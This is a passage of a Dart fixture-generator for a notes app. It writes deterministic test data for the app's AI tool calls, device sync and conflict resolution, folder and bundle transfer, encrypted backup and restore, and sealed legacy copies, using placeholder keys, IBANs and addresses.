          'sets': 3,
        },
      ),
      ('add_tally_field', {'id': plank.id, 'name': 'Rounds'}),
      (
        'rename_tally_field',
        {'id': squats.id, 'field': reps, 'name': 'Squats'},
      ),
      ('set_tally_field', {'id': squats.id, 'field': reps, 'target': 30}),
      ('set_tally', {'id': squats.id, 'sets': 2}),
      ('remove_tally_field', {'id': squats.id, 'field': weight}),
      (
        'make_session',
        {
          'text': 'Core',
          'pool': [plank.id, squats.id],
          'count': 1,
          'picking': 'least',
          'start': '2026-01-03',
          'times': ['07:00'],
          'rule': 'FREQ=WEEKLY;BYDAY=SA',
        },
      ),
      (
        'set_session',
        {
          'id': legs.id,
          'pool': [plank.id],
          'count': 2,
          'weekdayCounts': {'6': 1},
        },
      ),
      ('make_list', {'id': packing.id, 'list': 'checklist'}),
      ('add_line', {'id': packing.id, 'text': 'Charger'}),
      ('rename_line', {'id': toolLines[1], 'text': 'Hand saw'}),
      ('group_line', {'id': toolLines[2], 'under': true}),
      ('move_line', {'id': toolLines[0]}),
      ('remove_line', {'id': toolLines[3]}),
      ('set_checklist_agenda', {'id': tools.id, 'agenda': 'count'}),
      ('switch_list', {'id': errands.id}),
      ('list_to_plain', {'id': oldList.id}),
      (
        'set_reappear',
        {'id': bread, 'reappear': 'after', 'count': 2, 'unit': 'week'},
      ),
      ('set_shopping_agenda', {'id': groceries.id, 'agenda': 'lines'}),
      ('make_frog', {'id': taxes.id}),
      ('frog_to_plain', {'id': chores.id}),
      (
        'relate_notes',
        {
          'id': hotel.id,
          'other': trip.id,
          'kind': RelationKinds.related,
          'note': 'booked',
        },
      ),
      ('remove_relation', {'id': day1.id, 'relation': related}),
      (
        'order_parts',
        {
          'id': trip.id,
          'parts': [day2.id, day1.id],
        },
      ),
      (
        'make_person',
        {
          'id': ada.id,
          'givenName': 'Ada',
          'familyName': 'Lovelace',
          'birthday': '--12-10',
          'phones': [
            {'label': 'mobile', 'number': '+44 20 1234'},
          ],
        },
      ),
      (
        'set_person',
        {
          'id': charles,
          'addresses': [
            {
              'label': 'home',
              'street': 'Main Street 1',
              'postalCode': '10115',
              'locality': 'Berlin',
              'country': 'DE',
            },
          ],
          'emails': [
            {'address': 'charles@example.org'},
          ],
        },
      ),
      (
        'join_persons',
        {
          'id': keepPerson,
          'other': gonePerson,
          'picks': {'name': 'left'},
        },
      ),
      ('make_account', {'id': household.id, 'currency': 'eur'}),
      // A bank account Charles holds, never Mine (obf-1363).
      (
        'make_account',
        {
          'id': refund.id,
          'person': charles,
          'iban': 'de89 3704 0044 0532 0130 00',
          'bic': 'COBADEFFXXX',
          'holder': 'Charles Babbage',
        },
      ),
      (
        'set_account',
        {'id': giro.id, 'iban': 'GB82 WEST 1234 5698 7654 32', 'holder': 'Ada'},
      ),
      (
        'set_import_columns',
        {
          'note': giro.id,
          'date': 'Buchungstag',
          'amount': 'Betrag',
          'payeeOut': 'Empfänger',
          'payeeIn': 'Auftraggeber',
          'text': ['Verwendungszweck', 'Buchungstext'],
          'status': 'Status',
          'reference': 'Kundenreferenz',
        },
      ),
      ('add_category', {'name': 'Pets'}),
      ('add_category', {'name': 'Garden'}),
      ('rename_category', {'category': 'Pets', 'name': 'Animals'}),
      ('set_payee_rule', {'payee': 'REWE', 'category': 'Food'}),
      (
        'set_up_mailbox',
        {'host': 'imap.example.org', 'username': 'ada@example.org'},
      ),
      // Refused, and nothing drafted.
      ('edit_note', {'id': secret.id, 'text': 'Fine'}),
      ('file_note', {'id': pills.id, 'place': diary.id}),
      ('delete_place', {'id': diary.id, 'notesGo': 'trash'}),
      ('set_favourite', {'id': secret.id, 'favourite': true}),
      ('merge_notes', {'id': bank.id, 'into': milk.id}),
      ('set_sound', {'id': gone.id, 'sound': 'gong'}),
      ('set_renag', {'id': routine.id}),
      ('set_login', {'id': bank.id}),
      ('make_login', {'id': bank.id}),
      ('add_routine', {'start': '2026-01-02', 'times': <String>[]}),
      ('set_code_language', {'id': milk.id, 'language': 'source.rust'}),
      (
        'make_tally',
        {
          'id': secret.id,
          'fields': [
            {'name': 'Iron'},
          ],
        },
      ),
      ('make_session', {'pool': <String>[]}),
      ('set_person', {'id': milk.id, 'givenName': 'Milk'}),
      ('join_persons', {'id': keepPerson, 'other': keepPerson}),
      (
        'relate_notes',
        {'id': hotel.id, 'other': secret.id, 'kind': RelationKinds.related},
      ),
      (
        'set_import_columns',
        {'note': milk.id, 'date': 'Datum', 'amount': 'Betrag'},
      ),
      ('make_account', {'id': taxes.id}),
      ('make_account', {'id': taxes.id, 'person': milk.id}),
      ('set_account', {'id': giro.id}),
      ('set_account', {'id': milk.id, 'iban': 'DE89'}),
      ('add_category', {'name': 'Garden'}),
      ('set_reappear', {'id': toolLines[0], 'reappear': 'once'}),
      ('set_up_mailbox', {'host': 'imap example', 'username': 'ada'}),
      ('send_note', {'id': milk.id}),
    ];
    final answered = [
      for (final (name, args) in calls)
        () {
          final output = store.askTool(name, args, _europe, mayChange: true);
          return {
            'name': name,
            'args': args,
            'text': output.text,
            'isError': output.isError,
          };
        }(),
    ];
    final task = store.aiTask;
    final set = task == null ? null : store.pendingSet(task);
    _write(
      File('${out.path}/ask_changes.json'),
      '${_json.convert({
        'now': _iso(_held!),
        'system': askChangeSystem,
        'tools': askChangeTools(),
        'calls': answered,
        'task': task,
        'changes': [for (final c in set?.changes ?? const <PendingChange>[]) c.toJson()],
      })}\n',
    );
  } finally {
    store.close();
    _held = null;
  }
}

/// Writes the Area [name] as [Places.addArea] does, past its check
/// (obf-1220): one with a name another Area has, as it may arrive from
/// elsewhere. Its id.
String _arrivedArea(Store store, String name) => store.batch(() {
  final id = 'area:${Store.newId()}';
  store.append(id, PlaceKeys.type, PlaceKeys.typeArea);
  store.append(id, PlaceKeys.name, name);
  return id;
});

/// Writes the Topic [name] into [areaId] as [Places.addTopic] does, past
/// its check, as [_arrivedArea] writes an Area. Its id.
String _arrivedTopic(Store store, String areaId, String name) =>
    store.batch(() {
      final id = 'topic:${Store.newId()}';
      store.append(id, PlaceKeys.type, PlaceKeys.typeTopic);
      store.append(id, PlaceKeys.area, areaId);
      store.append(id, PlaceKeys.name, name);
      return id;
    });

/// The second Device's fixed key seed: bytes 33 to 64.
final _joinerSeed = Uint8List.fromList(List<int>.generate(32, (i) => 33 + i));

/// The settings of [store] that a sync reads: the keys it holds, its
/// Devices' and its Areas', and its own Profile (ADR 0017).
List<List<String>> _keySettings(Store store) => [
  for (final prefix in ['key:', 'areakey:', 'profile'])
    for (final (key, value) in store.localSettingsWithPrefix(prefix))
      [key, value],
];

/// Writes [store]'s log and its blobs under [dir]/[name].
void _writeDevice(Store store, Directory dir, String name) {
  final log = StringBuffer();
  for (final entry in store.allEntries()) {
    log.writeln(jsonEncode(entry.toJson()));
  }
  _write(File('${dir.path}/$name.jsonl'), log.toString());
  _writeBlobs(store, Directory('${dir.path}/$name'));
}

/// The joiner [a] and the host [b] sync, blobs included.
void _meet(Store a, Store b) {
  final done = answerSync(
    b,
    syncRequest(a, b.versionVector(), name: 'Phone'),
    name: 'Desk',
  )!;
  applyAnswer(a, done.answer);
  for (final ref in a.missingBlobs()) {
    final (kind, hash) = splitBlobRef(ref);
    if (b.blob(kind, hash) case final bytes?) a.putBlob(kind, hash, bytes);
  }
  for (final ref in (done.answer['wantBlobs'] as List).cast<String>()) {
    final (kind, hash) = splitBlobRef(ref);
    if (a.blob(kind, hash) case final bytes?) b.putBlob(kind, hash, bytes);
  }
}

/// Two Devices that met once and edited the same things offline since,
/// then a LAN session between them that finds the Conflicts, the host
/// picking a version of each, and a second session that carries the
/// picks over. Everything after the meeting is written at a held clock,
/// so the desktop core writes the same picks.
void _conflictsFixture(Directory root) {
  final out = Directory('${root.path}/conflicts');
  final host = _store();
  final joiner = Store.inMemory(
    clock: _clock,
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  )..setLocalSetting('author', 'Ada');
  try {
    final milk = Notes(host).capture('Buy milk');
    final mum = Notes(joiner).capture('Call mum');
    final house = Places(host).addArea('Household');
    final kitchen = Places(host).addTopic(house.id, 'Kitchen');
    final pills = Routines(host).create(
      'Pills',
      Schedule(
        start: Day(2026, 1, 5),
        times: [ClockTime(8, 0)],
        rule: Recurrence.parse('FREQ=DAILY'),
      ),
    );
    final packing = Notes(host).capture('Packing\nSocks\n✓ Tent\nMap').id;
    Checklists(host).make(packing);
    String line(String text) =>
        Checklists(host)
            .byNote(packing)!
            .lines
            .firstWhere((l) => l.text == text)
            .id;
    final socks = line('Socks');
    final tent = line('Tent');
    final map = line('Map');
    _meet(joiner, host);
    // Offline on both: the same text, the same Area name and the same
    // schedule changed apart; the same value written on both; a Topic
    // renamed on one side only; a Line renamed apart, and Lines checked
    // and unchecked apart, the later one winning.
    Notes(joiner).edit(milk.id, 'Buy oat milk');
    Notes(host).edit(milk.id, 'Buy milk and eggs');
    Places(host).rename(house.id, 'House');
    Places(joiner).rename(house.id, 'Home');
    Routines(host).reschedule(
      pills.id,
      Schedule(
        start: Day(2026, 1, 5),
        times: [ClockTime(9, 0)],
        rule: Recurrence.parse('FREQ=DAILY'),
      ),
    );
    Routines(joiner).reschedule(
      pills.id,
      Schedule(
        start: Day(2026, 1, 5),
        times: [ClockTime(8, 0)],
        rule: Recurrence.parse('FREQ=WEEKLY;BYDAY=MO,TH'),
      ),
    );
    Notes(host).edit(mum.id, 'Call mum tonight');
    Notes(joiner).edit(mum.id, 'Call mum tonight');
    Places(joiner).rename(kitchen.id, 'Cooking');
    Checklists(joiner).rename(socks, 'Wool socks');
    Checklists(host).rename(socks, 'Thick socks');
    Checklists(host).uncheck(tent);
    Checklists(joiner).uncheck(tent);
    Checklists(joiner).check(tent);
    Checklists(host).check(map);
    Checklists(joiner).check(map);
    Checklists(joiner).uncheck(map);

    _writeDevice(host, out, 'host');
    _writeDevice(joiner, out, 'joiner');
    _write(
      File('${out.path}/settings.json'),
      '${_json.convert({'host': _keySettings(host), 'joiner': _keySettings(joiner)})}\n',
    );
    _held = _tick.add(const Duration(days: 1));
    final hostVector = host.versionVector();
    final request = syncRequest(joiner, hostVector, name: 'Phone');
    final done = answerSync(host, request, name: 'Desk')!;
    _write(File('${out.path}/vector.json'), '${_json.convert(hostVector)}\n');
    _write(File('${out.path}/request.json'), '${_json.convert(request)}\n');
    _write(File('${out.path}/answer.json'), '${_json.convert(done.answer)}\n');
    final back = applyAnswer(joiner, done.answer);
    final found = _conflicts(host.conflicts());
    if (jsonEncode(found) != jsonEncode(_conflicts(joiner.conflicts())) ||
        jsonEncode(found) != jsonEncode(_conflicts(done.session.conflicts)) ||
        jsonEncode(found) != jsonEncode(_conflicts(back.conflicts))) {
      throw StateError('the two Devices of the conflicts fixture disagree');
    }
    // The host keeps the older version of each.
    final mark = host.currentSeq();
    final picks = [
      for (final c in host.conflicts())
        [c.entity, c.unit, c.versions.length - 1],
    ];
    for (final [entity, unit, index] in picks) {
      final c = host.conflictOn(entity as String, unit as String)!;
      host.resolveConflict(c, c.versions[index as int]);
    }
    final picked = StringBuffer();
    for (final e in host.entriesAfter(mark)) {
      picked.writeln(jsonEncode(e.toJson()));
    }
    _write(File('${out.path}/picks.jsonl'), picked.toString());
    _meet(joiner, host);
    final expected = _expected(host)..remove('device');
    final joined = _expected(joiner)..remove('device');
    final list = _checklist(Checklists(host).byNote(packing)!);
    if (jsonEncode(expected) != jsonEncode(joined) ||
        jsonEncode(list) !=
            jsonEncode(_checklist(Checklists(joiner).byNote(packing)!)) ||
        host.conflicts().isNotEmpty) {
      throw StateError('the picks of the conflicts fixture did not land');
    }
    _write(
      File('${out.path}/expected.json'),
      '${_json.convert({'now': _held?.toIso8601String(), 'conflicts': found, 'picks': picks, 'after': expected, 'checklist': list})}\n',
    );
  } finally {
    host.close();
    joiner.close();
  }
}

/// The keys [store] holds, the own Profile's backup key among them (ADR
/// 0016).
List<List<String>> _keysWithBackup(Store store) => [
  ..._keySettings(store),
  ..._backupSettings(store),
];

/// The backup key [store] holds, with its sealed copy and version, and
/// its AXT key (ADR 0084).
List<List<String>> _backupSettings(Store store) => [
  for (final key in [
    AxtKey.setting,
    'backup:key',
    'backup:pass',
    'backup:version',
  ])
    if (store.localSetting(key) case final value?) [key, value],
];

/// The AXT key of bytes counted from [from] for the own Profile of
/// [store], taken as one sent by another of its Devices.
void _plantAxtKey(Store store, int from) {
  final key = base64.encode(List<int>.generate(32, (i) => (from + i) & 0xff));
  if (!store.takeAxtKey({'key': key, 'profile': store.ownProfile?.id})) {
    throw StateError('no AXT key planted');
  }
}

/// Gives [store] the backup key of bytes counted from [from], with a
/// sealed copy that is only bytes as well: what travels, not what opens.
void _plantBackupKey(Store store, int from) => store.keepBackupKeys(
  Uint8List.fromList(List<int>.generate(32, (i) => from + i)),
  BackupPass(
    const BackupKdf(memory: 64, iterations: 1),
    Uint8List.fromList(List<int>.generate(16, (i) => from + 100 + i)),
    Uint8List.fromList(List<int>.generate(72, (i) => from + 50 + i)),
  ),
  version: 1,
);

/// Two Devices that met once and wrote more since, then one more LAN
/// session between them: the logs and keys before it, the joiner's
/// request, the host's answer, and what both read after it.
void _sync(Directory root) {
  final out = Directory('${root.path}/sync');
  final host = _store();
  final joiner = Store.inMemory(
    clock: _clock,
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  )..setLocalSetting('author', 'Ada');
  try {
    // Met once: both planted some of the Starter Set, the joiner a Note
    // with a voice recording, the host one with a photo.
    Places(host).plantStarterSet({'work', 'meetings'});
    Places(joiner).plantStarterSet({'work', 'health', 'doctor'});
    final milk = Notes(joiner).capture('Buy milk', recordings: [_recording(2)]);
    final dentist = Notes(host).capture(
      'Call the dentist',
      photos: [_photo(5)],
      place: Places.starterId(PlaceKeys.typeTopic, 'meetings'),
    );
    _meet(joiner, host);
    // Since then: edits on both sides, one of them on the same field.
    Notes(joiner).edit(milk.id, 'Buy oat milk');
    Notes(host).edit(milk.id, 'Buy milk and eggs');
    Places(joiner)
        .rename(Places.starterId(PlaceKeys.typeArea, 'work'), 'Office');
    Notes(joiner).capture('Pills at eight', photos: [_photo(6)]);
    Notes(host).amend(dentist.id, 'Tuesday works');
    // Each made a Profile meanwhile, the host's named by the user, the
    // joiner's still the defaults: the joiner takes the host's over, and
    // with it the host's backup key in place of its own.
    host
      ..applyProfileDefaults(name: 'Desk')
      ..renameOwnProfile('Ada');
    joiner.applyProfileDefaults(name: 'Pixel 7');
    _plantBackupKey(host, 41);
    _plantBackupKey(joiner, 73);
    // And the AXT keys of their Profiles (ADR 0084): the joiner's gives
    // way to the kept Profile's.
    _plantAxtKey(host, 51);
    _plantAxtKey(joiner, 83);
    // The joiner hosts too: it names its certificate, which the host
    // keeps once the joiner's proof holds.
    joiner.hostIdentity(random: _counted(6000));

    _writeDevice(host, out, 'host');
    _writeDevice(joiner, out, 'joiner');
    _write(
      File('${out.path}/settings.json'),
      '${_json.convert({
        'host': _keysWithBackup(host),
        'joiner': [
          ..._keysWithBackup(joiner),
          for (final key in [HostIdentities.certKey, HostIdentities.keyKey])
            if (joiner.localSetting(key) case final value?) [key, value],
        ],
      })}\n',
    );
    final hostVector = host.versionVector();
    final request = syncRequest(
      joiner,
      hostVector,
      name: 'Phone',
      hostDevice: host.deviceId,
      pin: '246810',
    );
    final done = answerSync(host, request, name: 'Desk', pin: '246810')!;
    if (done.session.fingerprint != hex(joiner.hostIdentity().fingerprint)) {
      throw StateError('the host of the sync fixture lost the certificate');
    }
    _write(File('${out.path}/vector.json'), '${_json.convert(hostVector)}\n');
    _write(File('${out.path}/request.json'), '${_json.convert(request)}\n');
    _write(File('${out.path}/answer.json'), '${_json.convert(done.answer)}\n');
    applyAnswer(joiner, done.answer);
    _write(
      File('${out.path}/backup_keys.json'),
      '${_json.convert({'host': _backupSettings(host), 'joiner': _backupSettings(joiner)})}\n',
    );
    if (host.ownProfileCode != joiner.ownProfileCode ||
        joiner.recoveryCode != host.recoveryCode) {
      throw StateError('the joiner of the sync fixture kept its Profile');
    }
    _write(
      File('${out.path}/profile.json'),
      '${_json.convert({'host': _profileSettings(host), 'joiner': _profileSettings(joiner)})}\n',
    );
    _held = _tick.add(const Duration(days: 1));
    final expected = _expected(host)..remove('device');
    final joined = _expected(joiner)..remove('device');
    if (jsonEncode(expected) != jsonEncode(joined)) {
      throw StateError('the two Devices of the sync fixture disagree');
    }
    _write(File('${out.path}/expected.json'), '${_json.convert(expected)}\n');
  } finally {
    host.close();
    joiner.close();
  }
}

/// The own Profile's settings of [store], as a map.
Map<String, String> _profileSettings(Store store) => {
  for (final (key, value) in store.localSettingsWithPrefix('profile'))
    key: value,
};

/// Counted bytes for keys and nonces, so the folder comes out the same
/// on every run: the [n]th call gives `n, n+1, …` from a start of its
/// own.
Uint8List Function(int) _counted(int start) {
  var n = start;
  return (length) {
    n++;
    return Uint8List.fromList([
      for (var i = 0; i < length; i++) (n * 37 + i) & 0xff,
    ]);
  };
}

/// Writes [folder] as it is under [out], one file per file.
void _writeFolder(MemorySyncFolder folder, Directory out) {
  for (final MapEntry(key: dir, value: files) in folder.dirs.entries) {
    for (final MapEntry(key: name, value: bytes) in files.entries) {
      final file = File('${out.path}/${dir.isEmpty ? '' : '$dir/'}$name');
      file.parent.createSync(recursive: true);
      file.writeAsBytesSync(bytes);
    }
  }
}

/// Two Devices that met once over LAN, so the joiner holds the host's
/// keys; the host writes more, a new Area among it, and syncs through
/// the shared folder: the logs and keys before, the folder the host
/// wrote with counted nonces, and what the joiner reads from it.
Future<void> _folder(Directory root) async {
  final out = Directory('${root.path}/folder');
  final keep = secretBytes;
  secretBytes = _counted(100);
  final host = _store();
  final joiner = Store.inMemory(
    clock: _clock,
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  )..setLocalSetting('author', 'Ada');
  try {
    final house = Places(host).addArea('Household');
    final kitchen = Places(host).addTopic(house.id, 'Kitchen');
    Notes(host).capture('Buy milk', place: kitchen.id);
    Notes(joiner).capture('Call mum');
    // One Profile since they met, renamed on the host since.
    host
      ..applyProfileDefaults(name: 'Desk')
      ..renameOwnProfile('Ada');
    joiner.applyProfileDefaults(name: 'Pixel 7');
    _meet(joiner, host);
    host.renameOwnProfile('Ada Lovelace');
    // Since: a new Area whose key goes only through the folder, Notes
    // in and out of Areas, a photo and a recording, a Note moved, an
    // Amend, a Routine and a Named Place.
    final doctor = Places(host).addArea('Doctor');
    final blood = Notes(host)
        .capture('Blood test on Friday', place: doctor.id, photos: [_photo(7)]);
    Notes(host).amend(blood.id, 'Fasting from midnight');
    final loose = Notes(host)
        .capture('nees mor sauce', recordings: [_recording(3)]);
    Notes(host).file(loose.id, kitchen.id);
    Notes(host).edit(loose.id, 'Needs more sauce');
    Notes(host).capture('Unsorted thought');
    Routines(host).create(
      'Pills',
      Schedule(start: Day(2026, 1, 5), times: [ClockTime(8, 0)]),
    );
    NamedPlaces(host).add('Home', Coordinates(52.52, 13.405), radius: 150);
    host.ensureAreaKeys();
    // Backups set up on the host: its keys file carries the backup key,
    // and its AXT key (ADR 0084).
    _plantBackupKey(host, 97);
    _plantAxtKey(host, 57);

    _writeDevice(host, out, 'host');
    _writeDevice(joiner, out, 'joiner');
    _write(
      File('${out.path}/settings.json'),
      '${_json.convert({'host': _keysWithBackup(host), 'joiner': _keysWithBackup(joiner)})}\n',
    );
    final folder = MemorySyncFolder();
    final nonces = _counted(1000);
    final wrote = await folderSync(
      host,
      folder,
      nonce: () => nonces(sealNonceBytes),
    );
    _writeFolder(folder, Directory('${out.path}/$syncFolderRoot'));
    _held = _tick.add(const Duration(days: 1));
    final read = await folderSync(joiner, folder);
    final expected = _expected(joiner)..remove('device');
    final written = _expected(host)..remove('device');
    if (jsonEncode(expected) != jsonEncode(written) ||
        read.unreadable != 0 ||
        joiner.ownProfile?.name != 'Ada Lovelace' ||
        joiner.recoveryCode != host.recoveryCode) {
      throw StateError('the joiner of the folder fixture did not read it all');
    }
    _write(
      File('${out.path}/profile.json'),
      '${_json.convert({'joiner': _profileSettings(joiner)})}\n',
    );
    _write(
      File('${out.path}/expected.json'),
      '${_json.convert({'entriesOut': wrote.entriesOut, 'blobsOut': wrote.blobsOut, 'applied': read.applied.length, 'blobsIn': read.blobsIn, 'backupKey': _backupSettings(joiner), 'read': expected})}\n',
    );
  } finally {
    secretBytes = keep;
    host.close();
    joiner.close();
  }
}

/// Two Devices that met once over LAN; the host writes more, a new Area
/// among it, and writes a bundle for the joiner with counted nonces: the
/// logs, keys and what the host was told the joiner holds before, the
/// bundle, and what the joiner reads from it.
Future<void> _bundle(Directory root) async {
  final out = Directory('${root.path}/bundle')..createSync(recursive: true);
  final keep = secretBytes;
  secretBytes = _counted(200);
  final host = _store();
  final joiner = Store.inMemory(
    clock: _clock,
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  )..setLocalSetting('author', 'Ada');
  try {
    final house = Places(host).addArea('Household');
    Notes(host).capture('Buy milk', place: house.id);
    Notes(joiner).capture('Call mum');
    _meet(joiner, host);
    // Since: what the bundle carries, and nothing from before.
    final doctor = Places(host).addArea('Doctor');
    Notes(
      host,
    ).capture('Blood test on Friday', place: doctor.id, photos: [_photo(11)]);
    Notes(host)
        .capture('Hum this', place: house.id, recordings: [_recording(5)]);
    Notes(host).capture('Unsorted thought');
    host.ensureAreaKeys();
    // Each made a Profile since and named it: "Which one is you?" waits
    // on the joiner.
    host
      ..applyProfileDefaults(name: 'Desk')
      ..renameOwnProfile('Ada');
    joiner
      ..applyProfileDefaults(name: 'Pixel 7')
      ..renameOwnProfile('Ada L.');

    _writeDevice(host, out, 'host');
    _writeDevice(joiner, out, 'joiner');
    List<List<String>> settings(Store store) => [
      ..._keySettings(store),
      for (final (key, value) in store.localSettingsWithPrefix('held:'))
        [key, value],
    ];
    _write(
      File('${out.path}/settings.json'),
      '${_json.convert({'host': settings(host), 'joiner': settings(joiner)})}\n',
    );
    final nonces = _counted(2000);
    final file = '${out.path}/host.$bundleExtension';
    final wrote = await writeBundle(
      host,
      file,
      forDevice: joiner.deviceId,
      nonce: () => nonces(sealNonceBytes),
    );
    _held = _tick.add(const Duration(days: 1));
    final read = await importBundle(joiner, file);
    final expected = _expected(joiner)..remove('device');
    final written = _expected(host)..remove('device');
    if (wrote == null ||
        jsonEncode(expected) != jsonEncode(written) ||
        read.unreadable != 0 ||
        joiner.profileQuestion?.profile.name != 'Ada') {
      throw StateError('the joiner of the bundle fixture did not read it all');
    }
    _write(
      File('${out.path}/profile.json'),
      '${_json.convert({'joiner': _profileSettings(joiner)})}\n',
    );
    _write(
      File('${out.path}/expected.json'),
      '${_json.convert({'entries': wrote.entries, 'blobs': wrote.blobs, 'applied': read.applied.length, 'blobsIn': read.blobsIn, 'held': joiner.localSetting('held:${host.deviceId}'), 'read': expected})}\n',
    );
  } finally {
    secretBytes = keep;
    host.close();
    joiner.close();
  }
}

/// The Device settings of Ada's Device in the backup fixture besides the
/// playback speed: carried for both apps, for one alone, the speech model,
/// one with a value not offered and one bound to the Device.
const _backupDeviceSettings = [
  ('theme', 'dark'),
  ('quietHours', '21:30-07:00'),
  ('renagMinutes', '15'),
  ('recordingPauseSeconds', '5'),
  ('tipsOff', 'true'),
  ('twoRowEditorOff', 'true'),
  ('alertsOff', 'true'),
  ('speechModel', 'small:file'),
  ('textSize', 'huge'),
  ('alarmSound', 'content://media/internal/audio/media/42'),
];

/// The new Device's fixed key seed in the backup fixture: bytes 65 to 96.
final _restoredSeed = Uint8List.fromList(List<int>.generate(32, (i) => 65 + i));

/// Ada's Device with Areas, a Shared Area, Notes with a photo and a
/// recording longer than a chunk, a Routine checked off, a Moment,
/// another Device's key and her Profile sets Backups up with the
/// standard cost and writes a Backup with counted random bytes; a new
/// Device restores it with the passphrase at a held clock, her Profile
/// with it.
Future<void> _backupFixture(Directory root) async {
  final out = Directory('${root.path}/backup')..createSync(recursive: true);
  final keep = secretBytes;
  secretBytes = _counted(600);
  final ada = _store();
  final restored = Store.inMemory(
    clock: _clock,
    newKey: () => SigningKey.fromSeed(_restoredSeed),
  );
  try {
    final house = Places(ada).addArea('Household');
    final mark = ada.currentSeq();
    final milk = Notes(ada).capture(
      'Buy milk',
      place: house.id,
      photos: [_photo(13)],
      recordings: [
        Uint8List.fromList(List.generate(140000, (i) => (i * 7 + 3) & 0xff)),
      ],
    );
    ada.addMoment(seq: mark, cause: MomentCause.sync, label: 'Desk');
    Notes(ada).amend(milk.id, 'Oat milk, "the green one"');
    final pills = Routines(ada).create(
      'Pills',
      Schedule(start: Day(2026, 1, 5), times: [ClockTime(8, 0)]),
    );
    Routines(ada)
        .markDone(pills.id, Occurrence(Day(2026, 1, 5), ClockTime(8, 0)));
    final family = Places(ada).addArea('Family');
    ada.ensureAreaKeys();
    ada.share(family.id);
    final joiner = Store.inMemory(
      newKey: () => SigningKey.fromSeed(_joinerSeed),
    );
    ada.learnKeys([joiner.ownKeyRecord], verifiedDevice: joiner.deviceId);
    joiner.close();
    // Her Profile, named by her, goes into the Backup and comes back,
    // with its AXT key (ADR 0084).
    ada
      ..applyProfileDefaults(name: 'Desk')
      ..renameOwnProfile('Ada');
    _plantAxtKey(ada, 61);
    // The Device settings a Backup carries (obf-1098), the phone's alone
    // among them, one not offered and one bound to the
    // Device, which stay behind.
    ada.playbackSpeed = 1.5;
    for (final (key, value) in _backupDeviceSettings) {
      ada.setLocalSetting(key, value);
    }
    const passphrase = 'Grüße an die Katze';
    final code = await setUpBackups(ada, passphrase);
    final moment = ada.momentRows().single;

    _writeDevice(ada, out, 'device');
    _write(
      File('${out.path}/settings.json'),
      '${_json.convert({
        'device': [
          ..._keySettings(ada),
          for (final (key, value) in ada.localSettingsWithPrefix('backup:')) [key, value],
          if (ada.localSetting(AxtKey.setting) case final key?) [AxtKey.setting, key],
          ['playbackSpeed', '${ada.playbackSpeed}'],
          for (final (key, value) in _backupDeviceSettings) [key, value],
        ],
      })}\n',
    );
    _write(
      File('${out.path}/moments.json'),
      '${_json.convert([
        {'seq': moment.seq, 'cause': moment.cause, 'label': moment.label, 'at': moment.at.toIso8601String()},
      ])}\n',
    );
    _held = _tick.add(const Duration(days: 1));
    secretBytes = _counted(5000);
    final file = '${out.path}/backup.$backupExtension';
    final counts = await writeBackup(ada, file);
    final carried = carriedSettings(ada);

    final header = readBackupHeader(file);
    if (header == null) throw StateError('the backup fixture has no header');
    final byPass = await unlockBackup(header, passphrase: passphrase);
    final byCode = await unlockBackup(header, recoveryCode: code);
    if (byPass == null || byCode == null || hex(byPass) != hex(byCode)) {
      throw StateError('the backup fixture does not open');
    }
    _held = _held!.add(const Duration(days: 1));
    final result = await restoreBackup(restored, file, byPass);
    final log = StringBuffer();
    for (final entry in restored.allEntries()) {
      log.writeln(jsonEncode(entry.toJson()));
    }
    _write(File('${out.path}/restored.jsonl'), log.toString());
    final expected = _expected(restored)..remove('device');
    final before = _expected(ada)..remove('device');
    before['now'] = expected['now'];
    if (result.roles != 1 ||
        jsonEncode(expected['notes']) != jsonEncode(before['notes']) ||
        restored.ownProfileCode != ada.ownProfileCode) {
      throw StateError('the backup fixture did not restore it all');
    }
    _write(
      File('${out.path}/expected.json'),
      '${_json.convert({
        'passphrase': passphrase,
        'recoveryCode': code,
        'backupKey': hex(byPass),
        'created': header.created.toIso8601String(),
        'counts': {'entries': counts.entries, 'moments': counts.moments, 'keys': counts.keys, 'pinned': counts.pinned, 'blobs': counts.blobs},
        'restoredAt': restored.clock().toIso8601String(),
        'roles': result.roles,
        'moments': [
          for (final m in restored.momentRows()) {'seq': m.seq, 'cause': m.cause, 'label': m.label, 'at': m.at.toIso8601String()},
        ],
        'settings': [
          for (final (key, value) in restored.localSettingsWithPrefix(''))
            if (key != 'device' && key != 'signseed') [key, value],
        ],
        'carried': carried,
        'taken': {
          for (final app in SettingsApp.values) app.name: [
              for (final (key, value) in takenSettings(carried, app)) [key, value],
            ],
        },
        'read': expected,
      })}\n',
    );
  } finally {
    secretBytes = keep;
    ada.close();
    restored.close();
  }
}

/// The bytes the legacy fixture seals as a Backup: 2500 of them, so the
/// copy holds two whole chunks of 1024 and a shorter last one.
Uint8List _legacyInner() =>
    Uint8List.fromList(List.generate(2500, (i) => (i * 7 + 3) & 0xff));

/// A Legacy copy (obf-1201, ADR 0066) of fixed bytes with a fixed content
/// key, sealed at chunks of 1024 for two Legacy Contacts, the Devices of
/// [_joinerSeed] and [_restoredSeed] with fixed Legacy keys, with random
/// bytes counted from 9001 on; their Sheets, what each opens and the
/// notices Ada's Device of [_seed] signs for the copy and a removal.
Future<void> _legacyFixture(Directory root) async {
  final out = Directory('${root.path}/legacy')..createSync(recursive: true);
  final work = Directory.systemTemp.createTempSync('oldbrainfix_legacy_');
  try {
    final inner = File('${work.path}/inner.$backupExtension')
      ..writeAsBytesSync(_legacyInner());
    final contentKey = Uint8List.fromList(List.generate(32, (i) => 100 + i));
    final contacts = [
      (seed: _joinerSeed, key: List.generate(32, (i) => 140 + i)),
      (seed: _restoredSeed, key: List.generate(32, (i) => 180 + i)),
    ];
    final created = DateTime.utc(2026, 1, 2, 10);
    final file = '${out.path}/legacy.$legacyExtension';
    final hash = await sealLegacyCopy(
      backupPath: inner.path,
      contentKey: contentKey,
      to: [
        for (final c in contacts)
          (key: c.key, box: boxPublicOf(boxSecretOf(c.seed))),
      ],
      created: created,
      outPath: file,
      chunk: 1024,
      random: _counted(9000),
    );
    // Each contact opens it with their Sheet on their own Device alone.
    for (final (i, c) in contacts.indexed) {
      final opened = '${work.path}/opened-$i';
      final key = await openLegacyCopy(
        file,
        c.key,
        boxSecretOf(c.seed),
        opened,
      );
      if (hex(key) != hex(contentKey) ||
          hex(File(opened).readAsBytesSync()) != hex(_legacyInner())) {
        throw StateError('the legacy fixture does not open');
      }
    }
